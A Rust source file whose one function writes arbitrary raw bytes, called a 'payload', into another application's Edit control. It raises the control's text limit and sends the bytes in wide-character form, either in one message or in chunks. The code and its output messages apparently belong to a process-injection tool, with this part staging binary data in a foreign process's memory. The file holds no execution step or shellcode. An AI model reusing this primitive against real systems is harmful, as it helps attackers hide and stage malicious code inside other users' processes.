use windows::Win32::Foundation::{HWND, LPARAM, LRESULT, WPARAM};
use windows::Win32::UI::WindowsAndMessaging::{
    IsWindow, SendMessageW, WM_GETTEXTLENGTH, WM_SETTEXT,
};

const EM_SETLIMITTEXT: u32 = 0x00C5;
const EM_SETSEL: u32 = 0x00B1;
const EM_REPLACESEL: u32 = 0x00C2;

const CHUNK_SIZE: usize = 1024 * 1024; // 1 MB per message

pub fn send_message(target_window: HWND, raw_data: &mut Vec<u8>) -> bool {
    unsafe {
        if !IsWindow(Some(target_window)).as_bool() {
            println!("[-] HWND is not an active window");
            return false;
        }

        // 2 payload bytes = 1 wchar
        if raw_data.len() % 2 == 1 {
            raw_data.push(0x00); // never split a code-unit pair
        }
        raw_data.extend_from_slice(&[0x00, 0x00]); // NUL wchar terminator

        let chars = raw_data.len() / 2;

        // raise the Edit control's text limit to the counts TCHARs
        // required for the EM_REPLACESEL
        let limit = chars.saturating_add(1024).min(0x7FFF_FFFE);
        SendMessageW(
            target_window,
            EM_SETLIMITTEXT,
            Some(WPARAM(limit)),
            Some(LPARAM(0)),
        );

        println!(
            "[+] limit={} chars, sending {} bytes...",
            limit,
            raw_data.len() - 2
        );

        let ok = if chars <= CHUNK_SIZE / 2 {
            // small payload: one wholesale replace
            let result: LRESULT = SendMessageW(
                target_window,
                WM_SETTEXT,
                Some(WPARAM(0)),
                Some(LPARAM(raw_data.as_ptr() as isize)),
            );
            result.0 != 0
        } else {
            // large payload: chunked appends at the current end of text
            for chunk in raw_data.chunks(CHUNK_SIZE) {
                let mut buf = chunk.to_vec();
                buf.extend_from_slice(&[0x00, 0x00]); // EM_REPLACESEL also needs a terminator

                let len = SendMessageW(
                    target_window,
                    WM_GETTEXTLENGTH,
                    Some(WPARAM(0)),
                    Some(LPARAM(0)),
                )
                .0 as usize;

                SendMessageW(
                    target_window,
                    EM_SETSEL,
                    Some(WPARAM(len)),
                    Some(LPARAM(len as isize)),
                );
                SendMessageW(
                    target_window,
                    EM_REPLACESEL,
                    Some(WPARAM(0)),
                    Some(LPARAM(buf.as_ptr() as isize)),
                );
            }
            true
        };

        if ok {
            println!("[+] payload written into the Edit control");
        } else {
            println!("[-] write failed (target OOM, or limit still hit)");
        }
        ok
    }
}
